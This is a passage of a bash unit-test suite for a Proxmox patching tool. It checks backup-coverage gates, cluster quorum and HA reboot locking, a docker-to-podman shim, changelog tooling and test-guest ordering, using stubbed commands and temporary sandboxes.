   "$(printf 'root\t125\tdisabled\t%s]\t2 errors: checking image updates for container 0123456789abcdef: x restarting unit web.service during rollback: y\n' "$PJ" | $PA apply | head -n 1) $(printf 'root\t125\tdisabled\t%s]\tsomething else\n' "$PJ" | $PA apply | head -n 1)"
eq "podauto: no labelled container (empty / null output) -> none" "none	0|none	0" \
   "$(printf 'root\t0\tdisabled\t\t\n' | $PA plan | head -n 1)|$(printf 'root\t0\tdisabled\tnull\t\n' | $PA apply | head -n 1)"
eq "podauto: a user podman couldn't be asked -> err line, never a failed update" \
   "none	0|podman auto-update: could not ask bob|err	bob	its systemd user manager is not running (loginctl enable-linger bob)" \
   "$(printf 'bob\t1\tdisabled\t\tits systemd user manager is not running (loginctl enable-linger bob)\n' | $PA apply | paste -sd'|')"
eq "podauto: unreadable JSON -> err, others still counted" "current	0|err	root	unreadable output: {oops" \
   "$(printf 'root\t0\tdisabled\t{oops\t\nalice\t0\tdisabled\t%s\t\n' "$(paj db pg false)" | $PA plan | sed -n '1p;3p' | paste -sd'|')"
unset -f paj
echo "== backups + restore drills (drill.py)"
DP="python3 -I $LIB/drill.py"; DW=$(mktemp -d); N0=1796100000
printf 'local\t[{"volid":"local:backup/vzdump-lxc-102-2026_11_30.tar.zst","vmid":102,"ctime":%s,"size":5000000000,"content":"backup","notes":"nightly"},{"volid":"local:backup/vzdump-lxc-102-2026_11_20.tar.zst","vmid":102,"ctime":%s,"size":4000000000,"content":"backup"},{"volid":"local:backup/vzdump-lxc-104-x.tar.zst","vmid":104,"ctime":%s,"size":1,"content":"backup","notes":"pve-patchpilot CT104 before update"}]\nnas\tnot json\n' $((N0 - 86400)) $((N0 - 11 * 86400)) $((N0 - 86400)) | $DP backups "pve-patchpilot " >"$DW/b"
eq "drill backups: own vs pve-patchpilot's update backups, newest first, bad storage skipped" "102 own $((N0 - 86400))|102 own $((N0 - 11 * 86400))|104 update $((N0 - 86400))" "$(awk -F'\t' '{print $1, $6, $3}' "$DW/b" | paste -sd'|')"
cat >"$DW/jobs.cfg" <<'JOBS'
vzdump: backup-all
	schedule 02:00
	all 1
	exclude 105,106
	storage nas
	enabled 1

vzdump: backup-some
	schedule sun 03:00
	vmid 107, 108
	storage local

vzdump: backup-off
	schedule daily
	vmid 109
	enabled 0

vzdump: backup-pool
	schedule mon
	pool media
	storage nas

realm-sync: other
	schedule daily
JOBS
printf 'media\t110,111\n' >"$DW/pools"
eq "drill jobs: all+exclude, vmid list, disabled skipped, pool members" \
   "backup-all|02:00|nas|100,102,104 backup-some|sun 03:00|local|107,108 backup-pool|mon|nas|110,111" \
   "$($DP jobs "$DW/jobs.cfg" 100,102,104,105,106 "$DW/pools" | tr '\t' '|' | paste -sd' ')"
$DP jobs "$DW/jobs.cfg" 100,102,104,105,106 "$DW/pools" >"$DW/j"
printf '100\tCT\tsolo\t3221225472\tlocal-lvm\n102\tCT\timmich\t0\tlocal-lvm\n104\tCT\told\t0\tlocal-lvm\n105\tCT\tkuma\t0\tlocal-lvm\n' >"$DW/g"
printf '105\tlocal:backup/x\t%s\t10\tlocal\town\n' $((N0 - 20 * 86400)) >>"$DW/b"
COV=$($DP coverage "$DW/g" "$DW/b" "$DW/j" "$N0" 8)
eq "coverage: job, recent backup -> ok" "ok" "$(awk -F'\t' '$1==102 {print $2}' <<<"$COV")"
eq "coverage: job covers it but no backup yet -> none" "none" "$(awk -F'\t' '$1==100 {print $2}' <<<"$COV")"
eq "coverage: only update backups don't count" "1" "$(awk -F'\t' '$1==104 && $2=="none"' <<<"$COV" | grep -c 'update backup(s), removed by retention')"
eq "coverage: backup made by hand, no job -> nojob" "nojob" "$(awk -F'\t' '$1==105 {print $2}' <<<"$COV")"
printf '100\tCT\tsolo\t3221225472\tlocal-lvm\n' >"$DW/g2"; : >"$DW/j2"
eq "coverage: no job, no backup -> says where the only copy is" "CT100 solo: no backup and no backup job (its data, 3.0 GiB used, exists only on local-lvm)" "$($DP coverage "$DW/g2" /dev/null "$DW/j2" "$N0" 8 | cut -f3)"
printf '102\tlocal:backup/old\t%s\t10\tlocal\town\n' $((N0 - 10 * 86400)) >"$DW/b3"
eq "coverage: job but newest backup too old -> old" "old" "$($DP coverage "$DW/g" "$DW/b3" "$DW/j" "$N0" 8 | awk -F'\t' '$1==102 {print $2}')"
# Proxmox Backup Server: content entries carry "verification": {"state": "ok"|"failed", "upid": ...}
printf 'pbs\t[{"volid":"pbs:backup/ct/102/2026-11-30T02:00:00Z","vmid":102,"ctime":%s,"size":9,"content":"backup","verification":{"state":"ok","upid":"x"}},{"volid":"pbs:backup/ct/104/a","vmid":104,"ctime":%s,"size":9,"content":"backup","verification":{"state":"failed"}},{"volid":"pbs:backup/ct/105/a","vmid":105,"ctime":%s,"size":9,"content":"backup","verification":"odd"}]\n' \
    $((N0 - 86400)) $((N0 - 86400)) $((N0 - 86400)) | $DP backups "pve-patchpilot" >"$DW/bv"
eq "drill backups: PBS verification state per backup (ok, failed, none)" "102 ok|104 failed|105 none" "$(awk -F'\t' '{print $1, $7}' "$DW/bv" | paste -sd'|')"
eq "coverage: newest backup failed verification -> badverify" "badverify" "$($DP coverage "$DW/g" "$DW/bv" "$DW/j" "$N0" 8 | awk -F'\t' '$1==104 {print $2}')"
eq "coverage: a verified backup says so" "1" "$($DP coverage "$DW/g" "$DW/bv" "$DW/j" "$N0" 8 | awk -F'\t' '$1==102' | grep -c ', verified)')"
gate() { $DP gate "$1" "$N0" "$2" "${3:-0}" <"$DW/gb" | cut -f1; }
{ printf '201\tpbs:a\t%s\t9\tpbs\town\tok\n' $((N0 - 86400))
  printf '202\tpbs:new\t%s\t9\tpbs\town\tfailed\n202\tpbs:old\t%s\t9\tpbs\town\tok\n' $((N0 - 3600)) $((N0 - 2 * 86400))
  printf '203\tpbs:a\t%s\t9\tpbs\town\tfailed\n' $((N0 - 3600))
  printf '204\tnas:a\t%s\t9\tnas\town\tnone\n' $((N0 - 86400))
  printf '205\tnas:a\t%s\t9\tnas\town\tnone\n' $((N0 - 5 * 86400))
  printf '206\tlocal:upd\t%s\t9\tlocal\tupdate\tnone\n' $((N0 - 3600)); } >"$DW/gb"
eq "gate: recent verified backup -> pass" "pass" "$(gate 201 2)"
eq "gate: newest failed verification, an older one within the window passed -> pass" "pass" "$(gate 202 3)"
eq "gate: ...but that older one is outside the window -> block" "block" "$(gate 202 1)"
eq "gate: the only recent backup failed verification -> block" "block|every backup of the last 2 day(s) failed verification (1, newest 2026-11-30)" \
   "$($DP gate 203 "$N0" 2 0 <"$DW/gb" | tr '\t' '|' | sed -E 's/newest [0-9-]+/newest 2026-11-30/')"
eq "gate: a recent backup on storage without verification -> pass; with BACKUP_GATE_VERIFIED=1 -> block" "pass block" "$(gate 204 2) $(gate 204 2 1)"
eq "gate: too old -> block, says how old" "block|no backup in the last 2 day(s)" "$($DP gate 205 "$N0" 2 0 <"$DW/gb" | tr '\t' '|' | cut -d: -f1)"
eq "gate: pve-patchpilot's own update backup doesn't count" "block|no backup at all" "$($DP gate 206 "$N0" 2 0 <"$DW/gb" | tr '\t' '|' | cut -d' ' -f1-4)"
eq "gate: unknown guest -> block" "block" "$(gate 299 30)"
eq "gate: verified required, 1 failed + 1 unverified -> says so" "1" "$(printf '207\tp:a\t%s\t9\tp\town\tfailed\n207\tp:b\t%s\t9\tp\town\tnone\n' $N0 $N0 | $DP gate 207 "$N0" 2 1 | grep -c '2 recent, 1 failed verification, 1 not verified yet')"
eq "gate: six-column lines (older callers) still read as unverified" "pass" "$(printf '208\tl:a\t%s\t9\tl\town\n' $N0 | $DP gate 208 "$N0" 2 0 | cut -f1)"
unset -f gate
rm -rf "$DW"

echo "== migrate-from-autoupdate.sh (in a ROOT= sandbox)"
MR=$(mktemp -d); mkdir -p "$MR/etc/autoupdate/guests.d" "$MR/var/lib/autoupdate/guests" "$MR/etc/pve-patchpilot/guests.d"
printf 'NTFY_URL="http://192.0.2.1/t"\n' >"$MR/etc/autoupdate/autoupdate.conf"; printf 'OS_UPDATE=1\n' >"$MR/etc/autoupdate/guests.d/100.conf"
echo '{}' >"$MR/var/lib/autoupdate/last-run-guests.json"; chmod 755 "$MR/var/lib/autoupdate"
eq "migrate: dry run changes nothing" "0|no" "$(ROOT=$MR "$HERE/../tools/migrate-from-autoupdate.sh" >/dev/null 2>&1; echo $?)|$([ -e "$MR/etc/pve-patchpilot/pve-patchpilot.conf" ] && echo yes || echo no)"
eq "migrate: config + old names pinned, guests.d and state copied, state dir stays 0700, no systemctl" "0|3|yes|yes|700|600" \
   "$(ROOT=$MR "$HERE/../tools/migrate-from-autoupdate.sh" --apply >/dev/null 2>&1; echo $?)|$(grep -cE '^(SNAP_PREFIX|TAG_PREFIX|VZDUMP_NOTES_PREFIX)=' "$MR/etc/pve-patchpilot/pve-patchpilot.conf")|$([ -e "$MR/etc/pve-patchpilot/guests.d/100.conf" ] && echo yes)|$([ -e "$MR/var/lib/pve-patchpilot/last-run-guests.json" ] && echo yes)|$(stat -c %a "$MR/var/lib/pve-patchpilot")|$(stat -c %a "$MR/etc/pve-patchpilot/pve-patchpilot.conf")"
rm -rf "$MR"

echo "== cluster: per-node mode"
PVECM3='Quorum information
------------------
Quorate:          Yes

Votequorum information
----------------------
Expected votes:   3
Highest expected: 3
Total votes:      3
Quorum:           2  
Flags:            Quorate 

Membership information
----------------------
    Nodeid      Votes Name
0x00000001          1 192.0.2.11 (local)
0x00000002          1 192.0.2.12
0x00000003          1 192.0.2.13'
eq "quorum_spare: 3 nodes up -> one may reboot" "ok 3 2 1|0" "$(quorum_spare <<<"$PVECM3")|$?"
eq "quorum_spare: 3 nodes, one already down -> no" "no 2 2 1|1" "$(sed -e 's/^Total votes:      3/Total votes:      2/' -e '/0x00000003/d' <<<"$PVECM3" | quorum_spare)|$?"
eq "quorum_spare: 2 nodes -> no; with a QDevice vote -> ok" "no 2 2 1|ok 3 2 1" \
   "$(sed -e 's/Total votes:      3/Total votes:      2/' <<<"$PVECM3" | quorum_spare)|$(sed -e 's/0x00000003          1 192.0.2.13/0x00000000          1 Qdevice/' <<<"$PVECM3" | quorum_spare)"
eq "quorum_spare: two_node (quorum 1) -> ok" "ok 2 1 1" "$(sed -e 's/Total votes:      3/Total votes:      2/' -e 's/^Quorum:           2/Quorum:           1/' -e 's/Flags:            Quorate/Flags:            2Node Quorate WaitForAll/' <<<"$PVECM3" | quorum_spare)"
eq "quorum_spare: not quorate / garbage -> no" "no 3 2 1|no ? ? ?" "$(sed -e 's/Quorate:          Yes/Quorate:          No/' -e 's/Flags:            Quorate/Flags:/' <<<"$PVECM3" | quorum_spare)|$(echo nonsense | quorum_spare)"
eq "ha_guest_ids" "100 101" "$(printf 'vm: 100\n\tstate started\n\nct: 101\n\tgroup g1\n' | ha_guest_ids | paste -sd' ')"
eq "ha_started_on" "vm:100" "$(printf 'quorum OK\nmaster pve1 (active, x)\nservice vm:100 (pve1, started)\nservice ct:101 (pve1, stopped)\nservice vm:102 (pve2, started)\n' | ha_started_on pve1)"
eq "ha_migrates_on_shutdown" "0 1" "$(echo 'ha: shutdown_policy=migrate' | ha_migrates_on_shutdown; echo -n "$? "; echo 'keyboard: en-us' | ha_migrates_on_shutdown; echo $?)"
cl() { ( log() { echo "LOG $*"; }; NODE=$1; shift; "$@" ) 2>&1; }
eq "lock: pve1 takes it, pve2 is refused, pve2 can't release it" "0|1|node pve1 hold|pve1" \
   "$(cl pve1 cluster_lock_take; echo -n "$?|"; ( NODE=pve2; cluster_lock_take; echo -n "$?|${CLUSTER_WHY:0:14}|" ); cl pve2 cluster_lock_release >/dev/null; cut -d' ' -f1 "$(CLUSTER_LOCK_DIR)/owner")"
eq "lock: pve1 takes it again (idempotent), releases it" "0|gone" "$(cl pve1 cluster_lock_take; echo -n "$?|"; cl pve1 cluster_lock_release >/dev/null; [ -e "$(CLUSTER_LOCK_DIR)" ] || echo gone)"
mkdir -p "$(CLUSTER_LOCK_DIR)"; echo "pve3 $(( $(date +%s) - 7*3600 ))" >"$(CLUSTER_LOCK_DIR)/owner"
eq "lock: a stale one (7h > CLUSTER_LOCK_MAX_H) is taken over" "0|pve1|1" "$( (NODE=pve1; log() { echo "$*" >>"$PP_STATE_DIR/l"; }; cluster_lock_take; echo -n "$?|$(cut -d' ' -f1 "$(CLUSTER_LOCK_DIR)/owner")|$(grep -c 'taking over' "$PP_STATE_DIR/l")"; cluster_lock_release) )"
rm -f "$PP_STATE_DIR/l"
crc() { ( NODE=pve1; log() { :; }; pvecm() { printf '%s\n' "$PVECM"; }; ha-manager() { printf '%s\n' "$HAS"; }
          cluster_reboot_check; echo "$?|${CLUSTER_WHY:0:40}|$([ -e "$(CLUSTER_LOCK_DIR)" ] && echo locked)"; cluster_lock_release >/dev/null ) }
eq "reboot check: quorum to spare, no HA -> ok, takes the lock" "0||locked" "$(PVECM=$PVECM3 HAS="" DRY_RUN=0 crc)"
eq "reboot check: dry run -> ok, no lock" "0||" "$(PVECM=$PVECM3 HAS="" DRY_RUN=1 crc)"
eq "reboot check: would lose quorum -> deferred" "1|the cluster would lose quorum while this|" "$(PVECM=$(sed 's/Total votes:      3/Total votes:      2/' <<<"$PVECM3") HAS="" DRY_RUN=0 crc)"
eq "reboot check: HA started here, no migrate policy -> deferred" "1|HA resources run on this node (vm:100) a|" "$(PVECM=$PVECM3 HAS='service vm:100 (pve1, started)' DRY_RUN=0 crc)"
echo 'ha: shutdown_policy=migrate' >"$PP_PVE_DIR/datacenter.cfg"
eq "reboot check: HA started here + shutdown_policy=migrate -> ok" "0||locked" "$(PVECM=$PVECM3 HAS='service vm:100 (pve1, started)' DRY_RUN=0 crc)"
rm -f "$PP_PVE_DIR/datacenter.cfg"
mkdir -p "$(CLUSTER_LOCK_DIR)"; echo "pve2 $(date +%s)" >"$(CLUSTER_LOCK_DIR)/owner"
eq "reboot check: pve2 holds the lock and frees it while pve1 waits -> ok" "0|pve1|1" \
   "$( (NODE=pve1; W=$(mktemp); log() { echo "$*" >>"$W"; }; pvecm() { printf '%s\n' "$PVECM3"; }; ha-manager() { :; }
        sleep() { rm -rf "$(CLUSTER_LOCK_DIR)"; }; DRY_RUN=0; cluster_reboot_check; echo -n "$?|$(cut -d' ' -f1 "$(CLUSTER_LOCK_DIR)/owner")|$(grep -c 'waiting for' "$W")"; rm -f "$W"; cluster_lock_release) )"
mkdir -p "$(CLUSTER_LOCK_DIR)"; echo "pve2 $(date +%s)" >"$(CLUSTER_LOCK_DIR)/owner"
eq "reboot check: lock still held after CLUSTER_LOCK_WAIT_MIN -> deferred" "1|node pve2 holds" \
   "$( (NODE=pve1; log() { :; }; pvecm() { printf '%s\n' "$PVECM3"; }; ha-manager() { :; }; sleep() { :; }; CLUSTER_LOCK_WAIT_MIN=0 DRY_RUN=0
        cluster_reboot_check; echo "$?|${CLUSTER_WHY:0:15}") )"
rm -rf "$PP_PVE_DIR/pve-patchpilot"
mkdir -p "$PP_PVE_DIR/ha"; printf 'ct: 101\n\tstate started\n' >"$PP_PVE_DIR/ha/resources.cfg"
eq "is_ha_guest" "0 1" "$(is_ha_guest 101; echo -n "$? "; is_ha_guest 102; echo $?)"
rm -rf "$PP_PVE_DIR/ha" "$PP_PVE_DIR/pve-patchpilot"

echo "== Podman (docker CLI shim + compose provider check)"
eq "compose_verdict: docker, podman+docker-compose+socket -> ok" "0 0" "$(compose_verdict docker; echo -n "$? "; compose_verdict 'podman docker-compose socket'; echo $?)"
eq "compose_verdict: no socket -> enable podman.socket" "1|1" "$(compose_verdict 'podman docker-compose no-socket'; echo "$?|$(grep -c 'enable --now podman.socket' <<<"$COMPOSE_WHY")")"
eq "compose_verdict: podman-compose -> install docker-compose" "1|1" "$(compose_verdict 'podman podman-compose socket'; echo "$?|$(grep -c 'install docker-compose' <<<"$COMPOSE_WHY")")"
eq "compose_verdict: no provider, nothing at all" "1 1|no container engine found (docker or podman)" "$(compose_verdict 'podman none no-socket'; echo -n "$? "; compose_verdict none; echo "$?|$COMPOSE_WHY")"
gl() { # KIND -> can a command in a guest of that kind inherit the lock (fd 9)?
    ( k=$1; g_kind() { echo "$k"; }; exec 9>/dev/null
      timeout() { shift 2; "$@"; }; fd9() { [ -e /proc/$BASHPID/fd/9 ] && echo inherited || echo closed; }; pct() { fd9; }
      qm() { printf '{"exited":1,"exitcode":0,"out-data":"%s"}' "$(fd9)"; }; gsh 100 true; [ -e /proc/$BASHPID/fd/9 ] && echo "|kept" ) | tr -d '\n'; }
eq "gsh: a program left running in a guest can't hold the lock (container, VM); the run itself keeps it" "closed|kept closed|kept" "$(gl lxc) $(gl qemu)"
gs() { ( g_kind() { echo lxc; }; timeout() { shift 2; "$@"; }; pct() { while [ "$1" != -c ]; do shift; done; printf '%s' "$2"; }; gsh 100 "$1" ) }
eq "gsh: the shim only goes into scripts that use docker" "1|0" "$(gs 'docker ps' | grep -c 'podman-shim')|$(gs 'apt-get -s upgrade' | grep -c 'podman')"
PS=$(mktemp -d); mkdir -p "$PS/bin" "$PS/shim"
printf '#!/bin/sh\n[ "$1 $2" = "compose version" ] && echo ">>>> Executing external compose provider \\"/usr/bin/${FAKE_PROVIDER:-docker-compose}\\". Please see podman-compose(1)" >&2\necho "PODMAN $*"\n' >"$PS/bin/podman"
chmod 755 "$PS/bin/podman"
# the system's tools without any docker/podman of its own (CI runners have Docker in /usr/bin): only the stubs in $PS/bin count
mkdir -p "$PS/sys"; for f in /usr/bin/* /bin/*; do n=${f##*/}; case $n in docker*|podman*) continue ;; esac; [ -e "$PS/sys/$n" ] || ln -s "$f" "$PS/sys/$n"; done
# and the machine's own sockets don't count either (runners have a running Docker): they point into $PS, where there are none
ps_run() { local c="$PODMAN_SHIM_SH$1"; c=${c//\/var\/run\/docker.sock/$PS/docker.sock}; c=${c//\/run\/podman\/podman.sock/$PS/podman.sock}
           ( PATH=$PS/bin:$PS/sys; export PATH PP_SHIM_DIR=$PS/shim; sh -c "$c" ) 2>&1; }
eq "shim: podman, no docker -> docker runs podman (also for xargs)" "PODMAN ps -q|PODMAN inspect x" "$(ps_run 'docker ps -q')|$(ps_run 'echo x | xargs docker inspect')"
eq "shim: the docker wrapper it writes" '#!/bin/sh|exec podman "$@"' "$(paste -sd'|' "$PS/shim/docker")"
printf '#!/bin/sh\n[ "$1" = --version ] && { echo "Docker version 27.3.1"; exit 0; }\necho "DOCKER $*"\n' >"$PS/bin/docker"; chmod 755 "$PS/bin/docker"
eq "shim: a real docker CLI with a daemon (DOCKER_HOST) is left alone" "DOCKER ps" "$(DOCKER_HOST=tcp://x:2375 ps_run 'docker ps')"
eq "shim: a docker CLI without a daemon (Fedora's docker-compose brings one) -> podman" "PODMAN ps" "$(ps_run 'docker ps')"
eq "engine: podman + docker-compose, no socket" "podman docker-compose no-socket" "$(ps_run "$COMPOSE_ENGINE_SH")"
eq "engine: podman + podman-compose" "podman podman-compose no-socket" "$(FAKE_PROVIDER=podman-compose ps_run "$COMPOSE_ENGINE_SH")"
eq "engine: real docker with a daemon" "docker" "$(DOCKER_HOST=tcp://x:2375 ps_run "$COMPOSE_ENGINE_SH")"
printf '#!/bin/sh\n[ "$1" = --version ] && { echo "podman version 5.2.0"; exit 0; }\nexec podman "$@"\n' >"$PS/bin/docker"
eq "engine: podman-docker's wrapper is Podman, even with DOCKER_HOST" "podman docker-compose socket" "$(DOCKER_HOST=unix:///run/podman/podman.sock ps_run "$COMPOSE_ENGINE_SH")"
rm -rf "$PS"
eq "app_step: compose app on podman-compose -> skipped with a notice, rc 2" "2|compose /opt/app: skipped (podman podman-compose no-socket); |1" \
   "$( (RUN_DIR=$(mktemp -d); log() { :; }; GL=CT; COMPOSE_ENGINE_ID=""; gsh() { echo 'podman podman-compose no-socket'; }; notify_due() { return 0; }
        APP_LOG=""; app_step 102 beta compose:/opt/app apply; r=$?; echo "$r|$APP_LOG|$(grep -c 'install docker-compose' "$RUN_DIR/notices")"; rm -rf "$RUN_DIR") )"

if [ -r "$HERE/e2e.sh" ]; then
    echo "== e2e.sh: its scenarios"
    # two branches that each add a scenario take the same free number; merged, the second one finds its container there
    eq "e2e: every scenario has container numbers of its own" "" "$(grep -oE 'BASE \+ [0-9]+' "$HERE/e2e.sh" | sort | uniq -d | paste -sd,)"
    eq "e2e: ...and the numbers were found"  "1" "$([ "$(grep -cE 'BASE \+ [0-9]+' "$HERE/e2e.sh")" -gt 15 ] && echo 1)"
fi

echo "== nested tests: when the internet connection drops (tools/nested-net.sh, e2e.sh)"
if [ -r "$HERE/../tools/nested-net.sh" ] && [ -r "$HERE/e2e.sh" ]; then
    NN=$(mktemp -d)
    # curl = the next letter of $NN/seq: G answers, anything else (or none left) doesn't; sleep only counts
    nn() { ( NT_NET_PAUSE=0 NT_NET_URLS=$1; shift; . "$HERE/../tools/nested-net.sh"; : >"$NN/slept"
             curl() { local c; c=$(head -c 1 "$NN/seq"); sed -i 's/^.//' "$NN/seq"; [ "$c" = G ]; }
             sleep() { echo >>"$NN/slept"; [ "$(wc -l <"$NN/slept")" -lt "${NAPS:-99}" ] || exit 0; }; "$@" ) }
    echo GBG >"$NN/seq"; eq "nested-net: how many servers answer" "2" "$(nn 'a b c' net_answers)"
    echo GBGGGGG >"$NN/seq"; eq "nested-net: waits for three good checks in a row" "0|GG" "$(nn a net_wait; echo "$?|$(cat "$NN/seq")")"
    echo GBGGGBGG >"$NN/seq"; eq "nested-net: a check is good only if every server answers" "1" "$(nn 'a b' net_wait 0; echo $?)"
    rm -f "$NN/down"; echo BBGBBB >"$NN/seq"; NAPS=3 nn 'a b' net_watch "$NN/down"
    eq "nested-net: down = no server answers; one server's own trouble is not" "2" "$(wc -l <"$NN/down")"
    printf '100\n200\n300\n' >"$NN/down"
    eq "nested-net: failed checks since a moment, no file" "2 0" "$(nn a net_down_since "$NN/down" 200) $(nn a net_down_since "$NN/none" 0)"
    eq "nested-net: only suites that need the internet get a second try" "hostrun hostupdate hostupdate:good enc kuma byhand e2e:debian,vm" \
       "$(for x in unit host hostrun hostupdate hostupdate:good enc kuma byhand e2e:debian,vm; do nn a net_suite "$x" && echo "$x"; done | paste -sd' ')"
    rm -rf "$NN"; unset -f nn
    again() { ( eval "$(sed -n '/^NOW="" RAN/,/^}/p' "$HERE/e2e.sh")"; ONLY=debian,vm,docker; pass=0; fail=0; eval "$1"; to_run_again ); }
    eq "e2e: to run again: nothing after a clean run" "" "$(again 'want debian; want vm; want docker; FINISHED=1')"
    eq "e2e: to run again: the scenario with a failed check" "vm" "$(again 'want debian; want vm; BAD+=" $NOW"; want docker; FINISHED=1')"
    eq "e2e: to run again: broke off in the second one -> that one and the rest" "vm,docker" "$(again 'want debian; want vm')"
    unset -f again
fi

echo "== changelog files (tools/changelog.py)"
if [ -r "$HERE/../tools/changelog.py" ]; then
    CL() { python3 -I "$HERE/../tools/changelog.py" "$@" 2>&1; }
    eq "changelog: this checkout's files in changelog.d/ are well-formed" "|0" "$(CL check)|$(CL check >/dev/null; echo $?)"
    CD=$(mktemp -d); mkdir "$CD/changelog.d"
    printf '# Changelog\n\n## Unreleased\n\n**Host**\n- Old host entry,\n  in two lines.\n\n**Docs**\n- Old docs entry.\n\n## 0.9.0 (2026-01-01)\n\nText.\n\n**Host**\n- Released.\n' >"$CD/CHANGELOG.md"
    printf '**Guests**\n- New: one thing.\n' >"$CD/changelog.d/b.md"; printf '**Host**\n- New: another\n  thing.\n\n**Guests**\n- First by name.\n' >"$CD/changelog.d/a.md"
    want='**Host**|- Old host entry,|  in two lines.|- New: another|  thing.||**Docs**|- Old docs entry.||**Guests**|- First by name.|- New: one thing.'
    eq "changelog: groups put together, Unreleased first, then by file name" "$want" "$(CL show --root "$CD" | paste -sd'|')"
    cp "$CD/CHANGELOG.md" "$CD/before"; CL release 1.0.0 2026-02-03 --root "$CD" >/dev/null
    eq "changelog: release writes the section and keeps the older ones as they were" "# Changelog||## 1.0.0 (2026-02-03)||$want||$(sed -n '/^## 0.9.0/,$p' "$CD/before" | paste -sd'|')" "$(paste -sd'|' "$CD/CHANGELOG.md")"
    eq "changelog: ...and removes the files; nothing left to release" "0|1" "$(ls "$CD/changelog.d" | wc -l)|$(CL release 1.0.1 --root "$CD" | grep -c 'nothing to release')"
    printf '**Host**\n- Later.\n' >"$CD/changelog.d/c.md"
    eq "changelog: a version that exists is refused, nothing changes" "1|1|c.md" "$(CL release 1.0.0 --root "$CD" | grep -c 'already has a section 1.0.0')|$(grep -c '^## 1.0.0' "$CD/CHANGELOG.md")|$(ls "$CD/changelog.d")"
    rm "$CD/changelog.d/c.md"; cp "$CD/CHANGELOG.md" "$CD/kept"
    printf '# Changelog\n\n## Unreleased\n\n## 1.2.0 (2026-02-03)\n\nWords that\nwrap.\n\n**Host**\n- New: one\n  `long\n  thing`.\n  - Below it,\n    too.\n- Other.\n\n| A |\n|---|\n| 1 |\n\n```\na\n  b\n```\nafter\nit\n\n## 1.2 (2026-01-01)\n\n- Old.\n' >"$CD/CHANGELOG.md"
    eq "changelog: notes for the release page: that version only, wrapped lines joined, tables and code as they are" \
       'Words that wrap.~~**Host**~- New: one `long thing`.~  - Below it, too.~- Other.~~| A |~|---|~| 1 |~~```~a~  b~```~after it' "$(CL notes 1.2.0 --root "$CD" | paste -sd'~')"
    eq "changelog: notes for a version that has no section" "changelog: CHANGELOG.md has no section 1.2.1|1" "$(CL notes 1.2.1 --root "$CD")|$(CL notes 1.2.1 --root "$CD" >/dev/null; echo $?)"
    cp "$CD/kept" "$CD/CHANGELOG.md"
    CLB() { rm -f "$CD"/changelog.d/*; printf -- "$2" >"$CD/changelog.d/$1"; CL check --root "$CD" | sed 's/^changelog.d.//' | paste -sd'|'; }
    eq "changelog: an entry without a group" "x.md: line 1: starts without a group (**Name**)" "$(CLB x.md '- a\n')"
    eq "changelog: a blank line between entries" "x.md: line 4: no blank lines between entries" "$(CLB x.md '**G**\n- a\n\n- b\n')"
    eq "changelog: a group without an entry; no newline at the end" "x.md: a group without an entry|x.md: must end with one newline" "$(CLB x.md '**G**\n')|$(CLB x.md '**G**\n- a')"
    eq "changelog: plain text, a wrong file name" "x.md: line 2: neither a group|Big Name.md: name: only a-z" "$(CLB x.md '**G**\ntext\n' | cut -c1-36 | sed 's/ (.*//')|$(CLB 'Big Name.md' '**G**\n- a\n' | cut -d, -f1)"
    eq "changelog: a line that is too long" "x.md: line 2: longer than 120 characters" "$(CLB x.md "**G**\n- $(printf 'a%.0s' {1..119})\n")"
    eq "changelog: a malformed file stops the release" "1|0" "$(CLB x.md '- a\n' >/dev/null; CL release 2.0.0 --root "$CD" >/dev/null; echo $?)|$(grep -c '^## 2.0.0' "$CD/CHANGELOG.md")"
    rm -rf "$CD"; unset -f CL CLB
fi

echo "== test guests first (testfirst.py, testfirst.sh)"
TF=$(mktemp -d); TFP="$LIB/testfirst.py"; TN=1766545200   # now: 2025-12-24 03:00 UTC
mkdir -p "$TF/pve/lxc" "$TF/pve/qemu-server"
printf 'hostname: a\ntags: web;patchpilot-test\n' >"$TF/pve/lxc/105.conf"
printf 'hostname: b\ntags: patchpilot-tester\n\n[pp-1]\nhostname: b\ntags: patchpilot-test\n' >"$TF/pve/lxc/102.conf"
printf 'hostname: c\ntags: patchpilot-last;patchpilot-test\n' >"$TF/pve/lxc/110.conf"
printf 'name: v\n' >"$TF/pve/qemu-server/900.conf"; printf 'name: w\ntags: patchpilot-test\n' >"$TF/pve/qemu-server/901.conf"
eq "test guests: TEST_GUESTS with commas" "105 110 900 901" "$(PP_PVE_DIR=$TF/pve TEST_GUESTS="900,105, 999" test_guests | paste -sd' ')"
eq "test guests: the tag (not one in a snapshot's section, not a longer one) and TEST_GUESTS" "105 110 900 901" \
   "$(PP_PVE_DIR=$TF/pve TEST_GUESTS="900 105 999" test_guests | paste -sd' ')"
eq "test guests: none"          "" "$(PP_PVE_DIR=$TF/none test_guests)"
eq "order: test guests first, but the tag 'last' wins" "105 901 102 900 110" \
   "$(g_tags() { [ "$1" = 110 ] && echo patchpilot-last; }; PP_PVE_DIR=$TF/pve ORDER_LAST="" order_guests 102 105 110 900 901 | paste -sd' ')"
eq "OS key: Debian by release, Ubuntu by version, Alma by major" "debian 13|ubuntu 24.04|almalinux 9|debian|unknown" \
   "$(for o in "debian 13" "ubuntu 24.04" "almalinux 9.6" "debian " " "; do tf_oskey "$o"; echo; done | paste -sd'|')"

tfrec() { python3 -I "$TFP" record "$TF/s" 105 CT105 "debian 13" "$1" "${2:-/nonexistent}"; }; mkdir -p "$TF/s"
printf 'nginx 1.27.0-1\nzlib1g 9.9\n' >"$TF/offer"
printf 'P ii nginx 1.26.3-3\nP ii libc6 2.41-12\nP hi curl 8.14.1-2\nT 1766000000 nginx.list\nT 1766000100 libc6:amd64.list\nT 1766000200 curl.list\n' | tfrec "$TN" "$TF/offer"
eq "record (dpkg): installed when, on hold (*), offered but not installed (-)" \
   "#os debian 13;#label CT105;#looked $TN;curl,*,-;curl,8.14.1-2,1766000200;libc6,2.41-12,1766000100;nginx,1.26.3-3,1766000000;nginx,1.27.0-1,-;zlib1g,9.9,-" \
   "$(tr '\t\n' ',;' <"$TF/s/105.tsv" | sed 's/;$//')"
printf 'P ii nginx 1.27.0-1\nT 1766546000 nginx.list\n' | tfrec "$((TN + 86400))"
eq "record: it could not look for updates -> what it was offered stays, and when it last looked" "#looked $TN;nginx,1.27.0-1,1766546000;zlib1g,9.9,-" \
   "$(sed 1,2d "$TF/s/105.tsv" | tr '\t\n' ',;' | sed 's/;$//')"
printf 'R 1766000000 bash 0:5.2-1.el10\nR 1766000001 openssl-libs 1:3.2.2-16.el10\n' | tfrec "$TN"
